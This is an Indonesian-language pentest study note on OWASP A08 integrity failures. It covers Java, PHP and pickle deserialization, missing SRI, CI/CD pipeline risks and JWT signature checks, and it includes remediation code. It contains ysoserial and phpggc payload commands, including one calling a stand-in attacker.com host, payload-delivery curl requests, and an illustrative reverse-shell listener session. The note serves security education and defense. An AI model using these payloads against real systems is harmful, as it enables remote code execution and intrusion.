# A08:2021 — Software and Data Integrity Failures

> Pembahasan tuntas gaya Senior Penetration Tester/Bug Bounty Hunter:
> root cause teknis, pemetaan fitur/endpoint, metodologi eksploitasi
> step-by-step + payload/bypass, studi kasus PoC, dan remediasi. Murni
> belajar — eksekusi nyata deserialization tetap ikut `AGENTS.md` §9
> (`_playbooks/rce.md`), JWT/SAML signature bypass ikut §19
> (`_playbooks/sso-saml-jwt.md`).
>
> **Catatan kejujuran**: Dokumen ini memakai **cross-reference ke bukti
> nyata yang sudah dibahas di dokumen lain** (JWT signature verification
> — `excentia`, `magicestimations` tested-clean; VOX Cinemas weak HS256
> secret) karena validasi signature adalah salah satu bentuk konkret
> "data integrity". Sub-kelas lain (deserialization, CI/CD pipeline
> poisoning, missing SRI) memakai skenario **ilustratif** (`target.tld`
> fiktif) — belum ada temuan confirmed untuk sub-kelas itu di target
> internal kita per hari ini.

---

## 0. Taksonomi Sub-Kelas A08

A08 adalah kategori **baru** di edisi 2021, gabungan dari "Insecure
Deserialization" (sub-kelas sendiri di 2017) plus kelas baru soal
**rantai kepercayaan software** — CI/CD pipeline, auto-update, dan
integritas data yang dipertukarkan antar komponen. Inti semuanya: **data
atau kode diasumsikan datang dari sumber tepercaya dan tidak diubah di
tengah jalan, tapi tidak pernah ada verifikasi kriptografis yang
membuktikan asumsi itu benar**.

| Sub-kelas | Inti Masalah |
|---|---|
| **Insecure Deserialization** | Objek yang dikontrol attacker dideserialize tanpa verifikasi integritas/tipe |
| **CI/CD Pipeline Integrity Failure** | Build/deploy pipeline tidak memverifikasi integritas kode/dependency yang masuk |
| **Missing Subresource Integrity (SRI)** | Script/CSS dari CDN pihak ketiga dimuat tanpa verifikasi hash — kalau CDN disusupi, semua yang memuat resource itu ikut kena |
| **Auto-update tanpa verifikasi signature** | Aplikasi/firmware menerima update tanpa memverifikasi update itu benar dari vendor resmi |
| **Signature/integrity verification pada data yang dipertukarkan (JWT/SAML)** | Token/assertion yang **seharusnya** dibuktikan tidak diubah lewat signature, tapi verifikasinya bolong — dibahas detail di dokumen JWT kita, di sini sebagai bagian dari payung A08 yang lebih besar |

---

# BAGIAN I — Insecure Deserialization

## 1. Mekanisme & Root Cause

Terjadi ketika aplikasi **deserialize** (mengubah representasi
byte/string kembali jadi objek dalam memory) data yang **dikontrol
attacker**, tanpa verifikasi bahwa data itu memang berasal dari proses
serialisasi yang sah oleh aplikasi sendiri. Bahasa yang mendukung
deserialisasi "polymorphic" (bisa merekonstruksi objek dari tipe class
apa pun yang disebutkan di data serial) rawan **gadget chain attack**:
attacker tidak perlu menulis kode baru, cukup merangkai **kombinasi
class yang sudah ada** di classpath/dependency aplikasi sedemikian rupa
sehingga proses deserialisasi itu sendiri memicu efek samping berbahaya
(file write, eksekusi command, dst).

**Kode rentan (Java — `ObjectInputStream` langsung dari input user):**

```java
// VULNERABLE — deserialize byte stream dari request langsung, tanpa validasi tipe
ObjectInputStream ois = new ObjectInputStream(request.getInputStream());
Object obj = ois.readObject(); // proses deserialisasi JUGA menjalankan constructor/readObject()
                                 // custom dari class apa pun yang disebut di data serial
```

**Kode rentan (PHP — `unserialize()` pada input user):**

```php
<?php
// VULNERABLE
$userPrefs = unserialize($_COOKIE['preferences']);
// Kalau ada class di aplikasi yang punya magic method __wakeup()/__destruct()
// dengan efek samping berbahaya, attacker bisa trigger lewat objek serial yang di-craft
```

**Kode rentan (Python — `pickle.loads()`):**

```python
import pickle
# VULNERABLE — pickle BISA menjalankan kode arbitrary saat deserialize,
# ini bukan edge-case, ini DIDOKUMENTASIKAN RESMI oleh Python sendiri
data = pickle.loads(request.data)
```

### Kenapa gadget chain bisa langsung jadi RCE

Proses deserialisasi di banyak bahasa **otomatis memanggil method
tertentu** pada objek yang direkonstruksi (constructor, `__wakeup()`,
`readObject()`, `__reduce__()`). Kalau ada **satu class saja** di
classpath aplikasi (termasuk dari library pihak ketiga seperti
`commons-collections` di Java) yang method otomatis-terpanggil itu
punya efek samping yang bisa "dirangkai" (misal memanggil method lain,
yang memanggil method lain lagi, sampai akhirnya ke `Runtime.exec()`),
attacker bisa membangun **rangkaian objek (gadget chain)** yang,
begitu dideserialize, berakhir di eksekusi command sistem — **tanpa**
attacker pernah menulis baris kode baru di aplikasi target sama sekali.

## 2. Pemetaan Target

| Fitur | Kenapa Rawan | Indikator |
|---|---|---|
| Cookie/session yang menyimpan objek serialized (bukan JSON) | Java session management lama sering serialize objek session langsung ke cookie/file | Cookie value berawalan byte signature serialized Java (`rO0AB...` dalam base64, header `AC ED 00 05` dalam hex) |
| Fitur import/export data custom (bukan JSON/XML standar) | Format "proprietary" yang ternyata di balik layar pakai native serialization bahasa | File upload dengan ekstensi custom yang isinya serialized object |
| Message queue/cache (Redis, RabbitMQ) yang menyimpan objek serialized dari aplikasi | Kalau attacker bisa menulis ke queue/cache itu (lewat SSRF+protocol smuggling — lihat dokumen SSRF kita §6), payload serialized bisa diselipkan | Integrasi dengan Redis/queue yang reachable |
| Endpoint API lama/legacy yang menerima `Content-Type: application/x-java-serialized-object` | Signature jelas bahwa endpoint menerima serialized object langsung | Header `Content-Type` di request/response |

## 3. Metodologi & Eksploitasi

**Deteksi — cari signature serialized object:**

```bash
# Java serialized object (base64) biasanya berawalan "rO0AB"
# Hex signature: AC ED 00 05
echo "<base64-cookie-value>" | base64 -d | xxd | head -1
# Kalau output diawali "ac ed 00 05" → confirmed Java serialized object

# PHP serialized — format string khas: a:2:{...}, O:8:"ClassName":...
```

**Eksploitasi (Java — pakai `ysoserial`, tool lokal kita):**

```bash
# Generate payload gadget chain untuk library tertentu yang diketahui ada di classpath
java -jar ysoserial.jar CommonsCollections6 'curl http://attacker.com/pwned' > payload.bin

# Kirim payload ke endpoint/cookie yang vulnerable
curl -X POST https://target.tld/api/endpoint \
  -H "Content-Type: application/x-java-serialized-object" \
  --data-binary @payload.bin
```

**Eksploitasi (PHP — pakai `phpggc`, tool lokal kita):**

```bash
# Generate gadget chain PHP untuk framework tertentu (Laravel, Symfony, dll yang terdeteksi)
phpggc Laravel/RCE1 system 'id' -b > payload.txt

# Sisipkan ke parameter/cookie yang vulnerable
curl https://target.tld/ -H "Cookie: preferences=$(cat payload.txt)"
```

> ⚠️ Prasyarat penting: gadget chain hanya jalan kalau **library yang
> tepat** ada di classpath/dependency aplikasi target. Kalau tidak tahu
> stack dependency pastinya, coba beberapa payload gadget chain populer
> satu per satu (`ysoserial` sudah menyediakan puluhan varian untuk
> library Java populer berbeda).

## 4. Studi Kasus (Ilustratif)

```http
POST /api/preferences HTTP/1.1
Host: target.tld
Content-Type: application/x-java-serialized-object

[binary payload dari ysoserial CommonsCollections6]

HTTP/1.1 500 Internal Server Error
[... beberapa detik kemudian ...]
```

```bash
# Listener di sisi attacker
$ nc -lvp 4444
Connection from target-server-ip
$ whoami
tomcat
```

Reverse shell berhasil didapat hanya dari mengirim satu object
serialized yang di-craft — tanpa bug kode custom apa pun di aplikasi,
murni dari kombinasi library yang sudah ada.

**Chaining**: deserialization RCE → akses filesystem server → baca
credential database/config → pivot ke SQLi manual lewat akses DB
langsung, atau lanjut lateral movement ke jaringan internal.

## 5. Remediasi

```java
// Patched — JANGAN deserialize langsung dari input user yang tidak tepercaya.
// Kalau harus, pakai look-ahead deserialization dengan whitelist class yang ketat:
ObjectInputStream ois = new ObjectInputStream(inputStream) {
  @Override
  protected Class<?> resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException {
    if (!ALLOWED_CLASSES.contains(desc.getName())) {
      throw new InvalidClassException("Unauthorized deserialization", desc.getName());
    }
    return super.resolveClass(desc);
  }
};
```

```python
# Patched — pakai format data yang TIDAK mendukung eksekusi kode (JSON), bukan pickle
import json
data = json.loads(request.data)  # JSON tidak bisa memicu eksekusi kode via deserialisasi
```

| Lapisan | Mitigasi |
|---|---|
| Aplikasi | **Hindari format serialisasi native bahasa** (Java `Serializable`, PHP `serialize`, Python `pickle`) untuk data yang datang dari luar trust boundary — pakai JSON/Protobuf yang secara desain tidak bisa memicu eksekusi kode |
| Kalau harus pakai | Whitelist class yang boleh dideserialize (look-ahead deserialization), atau tanda tangani (sign) data serial dan verifikasi signature SEBELUM deserialize |
| Dependency | Audit classpath untuk library yang diketahui jadi sumber gadget chain populer (`commons-collections` versi lama, dst), upgrade ke versi yang sudah dipatch |

---

# BAGIAN II — Missing Subresource Integrity (SRI) pada Resource CDN

## 1. Mekanisme & Root Cause

Aplikasi memuat script/CSS dari CDN pihak ketiga **tanpa** atribut
`integrity` (hash kriptografis yang memverifikasi isi file belum
diubah). Kalau CDN itu **diretas**, atau attacker bisa melakukan
MITM/DNS-poisoning ke domain CDN tersebut, browser korban akan tetap
menjalankan script yang sudah disusupi **tanpa peringatan apa pun**,
karena tidak ada mekanisme verifikasi integritas sama sekali.

```html
<!-- VULNERABLE — tidak ada atribut integrity -->
<script src="https://cdn.example-thirdparty.com/library.js"></script>
```

## 2. Pemetaan Target

| Sinyal | Kenapa Rawan |
|---|---|
| Script dari CDN pihak ketiga (bukan first-party domain) tanpa `integrity`/`crossorigin` | Satu-satunya pertahanan kalau CDN itu disusupi adalah SRI — tanpanya, kompromise CDN = kompromise semua situs yang memuatnya |
| CDN yang bukan mayoritas (cdnjs, jsdelivr, unpkg sudah lazim dipasangi SRI secara default oleh generator kode modern) tapi self-hosted CDN internal kecil | CDN kecil/internal biasanya kurang ketat keamanannya dibanding provider besar |

## 3. Metodologi

```bash
# Cek semua <script src> di halaman, lihat mana yang punya integrity attribute
curl -s https://target.tld/ | grep -oE '<script[^>]*src="[^"]*"[^>]*>' | grep -v "integrity="
```

## 4. Remediasi

```html
<!-- Patched -->
<script src="https://cdn.example-thirdparty.com/library.js"
        integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
        crossorigin="anonymous"></script>
```

| Lapisan | Mitigasi |
|---|---|
| Aplikasi | Selalu generate `integrity` hash untuk setiap resource eksternal (tools SRI hash generator), browser otomatis **menolak eksekusi** script yang hash-nya tidak cocok |
| Arsitektur | Untuk resource kritis, pertimbangkan self-host (vendor/bundle sendiri) alih-alih selalu bergantung ke CDN eksternal |

---

# BAGIAN III — CI/CD Pipeline Integrity Failure

## 1. Mekanisme & Root Cause

Pipeline build/deploy yang tidak memverifikasi integritas kode/
dependency yang masuk — bisa lewat workflow CI yang dipicu dari
pull request pihak eksternal (attacker bisa "menjalankan kode" via PR
tanpa review), atau dependency yang ditarik dari registry publik tanpa
pinning versi/checksum.

| Pola Rentan | Contoh |
|---|---|
| GitHub Actions workflow yang trigger otomatis untuk PR dari fork manapun, dengan akses secret repo | `pull_request_target` yang checkout kode dari fork attacker lalu jalankan dengan akses secret milik repo asli |
| Dependency tanpa pinning versi exact | `npm install some-package` (tanpa lockfile yang di-commit) — versi terbaru yang ditarik bisa saja sudah disusupi sejak rilis terakhir (supply chain/dependency confusion) |
| Build artifact yang tidak ditandatangani sebelum deploy | Tidak ada cara memverifikasi artifact yang di-deploy benar-benar hasil build dari source yang di-review |

## 2-5. Ringkas

| Bagian | Isi |
|---|---|
| Pemetaan target | Repo publik dengan GitHub Actions workflow yang bisa dipicu eksternal; package registry (npm/PyPI) untuk dependency internal yang namanya bisa "ditebak" dan didaftarkan duluan oleh attacker (dependency confusion) |
| Metodologi | Audit `.github/workflows/*.yml` untuk trigger `pull_request_target`/`workflow_run` yang checkout kode fork dengan akses secret; cek apakah lockfile (`package-lock.json`, `composer.lock`) di-commit dan diverifikasi di CI (bukan `npm install` polos tanpa `--frozen-lockfile`) |
| Remediasi | Pin dependency ke versi+hash exact (lockfile wajib), workflow CI untuk PR eksternal dijalankan **tanpa** akses secret (gunakan `pull_request` biasa, bukan `pull_request_target`, atau environment approval manual sebelum workflow yang punya akses secret jalan); artifact signing (Sigstore/cosign) sebelum deploy produksi |

---

# BAGIAN IV — Signature/Integrity Verification pada Data yang Dipertukarkan (Cross-Reference)

Validasi signature pada JWT/SAML **adalah** mekanisme integrity
verification — kalau signature-nya tidak benar-benar divalidasi (atau
bisa dipalsukan lewat algoritma lain, lihat dokumen JWT kita), itu
secara teknis A08 (integritas data gagal diverifikasi), bukan cuma A07
(auth failure) — kedua kategori ini **overlap** untuk kasus JWT/SAML,
dan kita sudah bahas tuntas secara teknis di dokumen lain.

| Target | Hasil Pengujian | Relevansi ke A08 |
|---|---|---|
| `excentia` (Atlassian Connect JWT, HS256) | `tested-clean` — `alg:none` ditolak (400), payload diubah dengan signature asli ditolak (401) | Contoh integrity verification yang **benar**: signature benar-benar dicek, data yang diubah di tengah jalan terdeteksi dan ditolak |
| `magicestimations` (Atlassian Connect JWT) | `tested-clean` — alg whitelist + signature ditegakkan | Sama — integrity verification jalan sesuai desain |
| `infiniteathlete-ai` (OIDC/platform JWT, RS256) | `tested-clean` — HS256 dengan public key sebagai secret ditolak (401), `jku`/`x5u` injection tidak ada callback OOB | Contoh pertahanan terhadap **key confusion** — integritas tetap terjaga meski attacker tahu public key |
| `vox-reports` (VOX Cinemas, Apigee HS256) | Finding ditulis — secret dari dokumentasi tutorial publik | Integrity verification secara **mekanisme** jalan (signature dicek), tapi **key management**-nya gagal (secret bukan rahasia) — pelajaran bahwa integrity check hanya berguna kalau key-nya benar-benar rahasia |

Detail teknis lengkap (varian serangan, cara deteksi, tool) ada di
`_catatan-belajar/celah-kritis-dan-sinyal-arsitektur.md` §3 — tidak
diulang di sini untuk menghindari duplikasi.

---

## Referensi Internal

| Sumber | Fungsi |
|---|---|
| `AGENTS.md` §9 (`_playbooks/rce.md`) | Playbook deserialization RCE — eksekusi nyata |
| `AGENTS.md` §19 (`_playbooks/sso-saml-jwt.md`) | Playbook JWT/SAML signature bypass — eksekusi nyata |
| `_catatan-belajar/celah-kritis-dan-sinyal-arsitektur.md` §3 | JWT key confusion lengkap — dasar teknis Bagian IV dokumen ini |
| `~/tools/ysoserial.jar`, `~/tools/phpggc/phpggc` | Tool gadget chain deserialization (lihat AGENTS.md §8) |
